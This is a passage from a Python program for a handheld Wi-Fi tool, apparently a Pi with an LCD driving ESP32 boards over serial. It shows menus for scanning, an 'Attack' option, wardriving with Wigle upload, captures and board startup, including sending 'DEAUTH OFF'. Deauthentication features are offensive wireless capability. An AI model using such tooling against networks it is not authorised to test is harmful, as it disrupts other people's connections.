        except ImportError:
            wigle_lines.append("  ! requests missing")
        except Exception as e:
            wigle_lines.append(f"  ! {str(e)[:14]}")

    all_lines = stats_lines + wigle_lines
    scroll = 0
    while True:
        draw(all_lines[scroll:scroll+7] + ["~ UP/DN  KEY3=back"], title="WD STATS")
        btn = wait_btn("UP", "DOWN", "KEY1", "KEY3")
        if btn == "UP"    and scroll > 0:               scroll -= 1
        elif btn == "DOWN" and scroll < len(all_lines)-7: scroll += 1
        elif btn in ("KEY1", "KEY3"):                    return


# ── Wardrive picker ───────────────────────────────────────────────────────────
def screen_wardrive_picker():
    ITEMS = ["Capture", "Upload to Wigle", "Stats"]
    idx   = 0
    while True:
        lines = [f"{('> ' if i == idx else '  ')}{item}" for i, item in enumerate(ITEMS)]
        lines += ["---", "~ KEY3=back"]
        draw(lines, title="WARDRIVE")
        btn = wait_btn("UP", "DOWN", "OK", "KEY1", "KEY3")
        if btn == "UP":     idx = (idx - 1) % len(ITEMS)
        elif btn == "DOWN": idx = (idx + 1) % len(ITEMS)
        elif btn in ("KEY1", "KEY3"): return
        elif btn == "OK":
            if idx == 0:
                if not _wconnected:
                    screen_wardriving()
                else:
                    OPTS = ["Single  (C5 2G+5G)", "Dual    (C5=5G WROOM=2G)"]
                    ci   = 0
                    while True:
                        clines = [f"{('> ' if i == ci else '  ')}{o}" for i, o in enumerate(OPTS)]
                        clines += ["---", "~ KEY3=back"]
                        draw(clines, title="CAPTURE")
                        b2 = wait_btn("UP", "DOWN", "OK", "KEY1", "KEY3")
                        if b2 == "UP":     ci = (ci - 1) % len(OPTS)
                        elif b2 == "DOWN": ci = (ci + 1) % len(OPTS)
                        elif b2 in ("KEY1", "KEY3"): break
                        elif b2 == "OK":
                            if ci == 0: screen_wardriving()
                            else:       screen_wardriving_dual()
                            break
            elif idx == 1:
                screen_wigle_upload()
            elif idx == 2:
                screen_wardrive_stats()


# ── Main menu ─────────────────────────────────────────────────────────────────
def main_menu(cfg, wroom_cfg):
    ITEMS=["Scan All","Attack","Clear Scan","Band/Channel","C5 Status","Captures","Wardriving","Settings"]
    idx=0
    while True:
        c5_sym  = "+" if _connected   else "!"
        w_sym   = "+" if _wconnected  else "~"
        status  = f"{c5_sym}C5 {w_sym}WROOM"
        lines=[f"{('> ' if i==idx else '  ')}{item}" for i,item in enumerate(ITEMS)]+["---",status]
        draw(lines, title="C5+WROOM")
        btn=wait_btn("UP","DOWN","OK","KEY2","KEY3")
        if btn=="UP": idx=(idx-1)%len(ITEMS)
        elif btn=="DOWN": idx=(idx+1)%len(ITEMS)
        elif btn in ("KEY2","KEY3"): return
        elif btn=="OK":
            if   idx==0: screen_scan_all()
            elif idx==1: screen_attack()
            elif idx==2: screen_clear_scan()
            elif idx==3: screen_band_chan()
            elif idx==4: screen_status()
            elif idx==5: screen_captures()
            elif idx==6: screen_wardrive_picker()
            elif idx==7: screen_settings(cfg, wroom_cfg)

# ── Entry point ───────────────────────────────────────────────────────────────
def main():
    cfg = load_config(); wroom_cfg = load_wroom_config()
    draw_splash(); time.sleep(1.5)

    c5_port, wroom_port = assign_ports_by_plug_sequence()

    if not c5_port:
        c5_port = cfg["port"]

    if c5_port != cfg["port"]:
        cfg["port"] = c5_port; save_config(cfg)
    if wroom_port and wroom_port != wroom_cfg["port"]:
        wroom_cfg["port"] = wroom_port; save_wroom_config(wroom_cfg)

    draw(["~ Connecting C5...", f"~ {c5_port}"], title="C5+WROOM")
    connected = uart_connect(c5_port, cfg["baud"])
    if not connected:
        draw(["! C5 UART failed", f"~ {c5_port}", "---", "~ Check wiring", "~ KEY3=exit"], title="ERROR")
        wait_btn("KEY2","KEY3"); LCD.LCD_Clear(); GPIO.cleanup(); return
    draw(["+ C5 connected!", f"~ {c5_port}"], title="C5+WROOM")
    time.sleep(0.5)
    start_gps_poller()

    if wroom_port and wroom_port != c5_port:
        draw(["~ Connecting WROOM...", f"~ {wroom_port}"], title="C5+WROOM")
        wroom_ok = wroom_connect(wroom_port, wroom_cfg["baud"])
        if wroom_ok:
            time.sleep(0.5)
            wroom_send("STOP");        time.sleep(0.5)
            wroom_send("DEAUTH OFF");  time.sleep(0.2)
            wroom_send("SNIFF OFF");   time.sleep(0.2)
            wroom_send("BAND 2G");     time.sleep(0.2)
            wroom_flush()
            draw(["+ C5 connected!", "+ WROOM connected!", "~ WROOM idle, ready"], title="C5+WROOM")
        else:
            draw(["+ C5 connected!", "~ WROOM failed", "~ C5-only mode"], title="C5+WROOM")
    else:
        draw(["+ C5 connected!", "~ No WROOM", "~ C5-only mode"], title="C5+WROOM")
    time.sleep(1.2)

    main_menu(cfg, wroom_cfg)

    send_raw("STOP")
    if _wconnected: wroom_send("STOP")
    uart_disconnect(); wroom_disconnect()

    draw(["~ Disconnected", "~ Bye!"], title="C5+WROOM")
    time.sleep(1); LCD.LCD_Clear(); GPIO.cleanup()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Stopped")
    finally:
        uart_disconnect(); wroom_disconnect(); LCD.LCD_Clear(); GPIO.cleanup()